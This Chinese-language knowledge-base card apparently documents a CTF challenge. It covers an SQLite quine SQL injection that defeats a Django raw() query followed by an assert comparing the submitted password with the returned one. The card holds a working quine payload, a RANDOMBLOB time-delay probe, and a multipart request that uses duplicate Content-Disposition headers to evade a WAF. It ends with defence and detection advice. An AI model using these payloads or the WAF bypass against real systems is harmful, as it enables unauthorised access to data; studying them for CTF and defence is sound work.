---
id: web-generic-sqli-sqlite-replace-char-quine-raw-assert
title: SQLite 自引用 replace/char Quine：Django raw() 后 assert 校验密码等于返回值时构造“输出等于自身源码”绕过
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-replace-char-self-referential-quine-assert
tags:
- web
- sqli
- sqlite
- quine
- django
- raw-sql
- assert-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1032
  verified_at: '2026-12-10T07:40:36+08:00'
  notes: 已对照原文 supersqli 与图05/06/07/08核对：views.py 用 objects.raw 拼接 username/password 后 assert password == users[0].password 再返回 FLAG；先以 union select 1,2,3 ... RANDOMBLOB 时间盲注确认（图06 Burp Waiting），再提交 SQLite 版 quine：1 union select 1,2,replace(replace(...,char(34),char(39)),char(46),...) --，图08 响应 flag(testflag)，与卡片 PoC、响应描述一致；char(34)/char(39)/char(46) 替换与自引用模板说明正确。dedup 与 web-generic-sqli-replace-hex-self-referential-quine（MySQL 变量/十六进制版）、make-set-quote-derived-table-quine 为 related 非同链，本卡为 SQLite 方言+Django raw/assert 场景。未验证点：未本地复跑 quine SQL。无 sources/source_url。
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-replace-char-quine-raw-assert/
draft: false
kb_aliases:
- SQLite quine 注入
- replace(char(34),char(39)) quine
- Django raw assert 绕过
- 输出等于输入 quine
- 自引用 SQL payload
- users[0].password 比较绕过
---

## 一句话结论

当 Django 用 `Model.objects.raw("... username='%s' and password='%s'" % (username,password))` 拼接查询、随后 `assert password == users[0].password` 再返回敏感信息时，注入点不仅要能 UNION，还必须让数据库返回的 password 字段与提交的 payload **逐字节相等**；用 SQLite 的 `replace(replace('...',char(34),char(39)),char(46),'...')` 自引用表达式可构造 quine（输出等于自身源码），使 assert 通过，随后代码继续执行返回 flag。

## 原理

- 查询把提交的 `password` 原样拼进单引号字符串。普通 UNION 会让 `users[0].password` 变成注入返回的任意值，但 `assert password == users[0].password` 会拿它和**提交的整段 payload 字符串**比较，两者不等就进 except 返回 "wrong password"——这是 quine 注入的典型门槛。
- quine 的思路是让 SELECT 表达式在求值时"打印自己"：payload 是 `1' union select 1,2,<expr>-- `，其中 `<expr>` 由一个模板字符串经过 `replace` 把占位字符替换成构造自身所需的引号/点号，求值结果恰好等于 `<expr>` 的源码文本。
- SQLite 没有 MySQL 的 `@a:=`/`0x` 十六进制字面量便利，原文用两层 `replace` + `char()` 构造：
  - `replace('...', char(34), char(39))`：把模板中的双引号（char 34）替换成单引号（char 39），使表达式包含自引用所需的引号而源码里不出现单引号（避免破坏外层 SQL 字符串）；
  - 外层再 `replace(..., char(46), '.')`：把模板里的点号占位还原成 `.`；
  - 内嵌的模板与最终输出完全一致，因此 UNION 返回的 password 列等于提交的 payload 本身。
- `username='admin'` 由正常参数提供，UNION 行的 username 列填常量 2/任意值不影响 raw() 的模型映射；assert 只看 password 列。通过后执行流继续到 `os.environ.get('FLAG')`。
- 该手法与数据库无关的核心是"注入结果必须等于注入源码"；SQLite 版靠 `replace`/`char` 自引用实现，MySQL 版可用用户变量 `@a:=` 与 `HEX` 实现。

## 触发条件

- 应用拼接 SQL 后把查询结果与用户提交值做相等比较（登录、口令二次校验、注册回显等），且比较的是提交的原始字符串；
- 注入点可 UNION，且列数/列序与模型匹配（本例 3 列）；
- 数据库为 SQLite（`char()`、`replace()` 可用，无严格类型/长度截断干扰）；
- 外层 WAF 未拦截 `union`/`replace`/`char` 等关键字（本例 WAF 由前置 Go 代理只查部分参数，靠 multipart 解析差异绕过，见同批卡）。

## 利用步骤

1. 先确认注入类型与列数：用时间盲注 payload（如 SQLite `RANDOMBLOB` 大对象 / 条件延时）验证 password 参数进入 SQL 且可执行（原文先用 `LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000))))` 观察延时）。
2. 观察代码发现库中并无可用密码、且返回值会与提交值 assert 相等，确定需要 quine。
3. 构造自引用表达式：模板里写 `replace(replace("...",char(34),char(39)),char(46),".")`，内层模板复制最终 payload 文本。
4. 组装完整 payload：`1' union select 1,2,<expr>-- `，提交后 assert 通过，响应返回 flag。
5. 若长度受限，可精简模板字符或用十六进制/`chr()` 变体。

## PoC

```sql
-- SQLite 自引用 quine（原文变体之一）
1' union select 1,2,replace(replace('1" union select 1,2,replace(replace(".",char(34),char(39)),char(46),".")-- ',char(34),char(39)),char(46),'1" union select 1,2,replace(replace(".",char(34),char(39)),char(46),".")-- ')--
```

```http
POST /flag/ HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="username"

admin
------WebKitFormBoundary...
Content-Disposition: form-data; name="password"; filename="password";
Content-Disposition: form-data; name="password";

1' union select 1,2,replace(replace('1" union select 1,2,replace(replace(".",char(34),char(39)),char(46),".")-- ',char(34),char(39)),char(46),'1" union select 1,2,replace(replace(".",char(34),char(39)),char(46),".")-- ')--
------WebKitFormBoundary...--
```

```text
响应: "flag(testflag)"（assert 通过，代码返回环境变量 FLAG）
```

## 变体与关联

- MySQL/MariaDB 同类：`REPLACE(@a:=0x<模板hex>, 占位符, HEX(@a))` 自引用（见关联卡）；WAF 封禁 REPLACE/@ 时可用 `MAKE_SET` + `QUOTE` + 派生表别名。
- 其他 quine 载体：`printf`/`format` 自格式化、注释嵌套、`CONCAT` 分片拼自身。
- 关联同批"重复 Content-Disposition 绕过 Go WAF"卡：quine 需要把 `union select` 送进后端，前置 WAF 的 multipart 解析差异是入口前提。

## 检测与防御

- 防御：参数化查询（raw() 用 params 而不是 `%` 拼接）；不要用"返回值等于提交值"这种可被 quine 满足的校验；口令校验走哈希比对并统一错误响应。
- 检测：SQL 中出现 `replace(replace(...char(34)...char(39)...` 自引用结构、`union select` 返回字符串与输入高度相似；响应从错误页变为敏感数据。
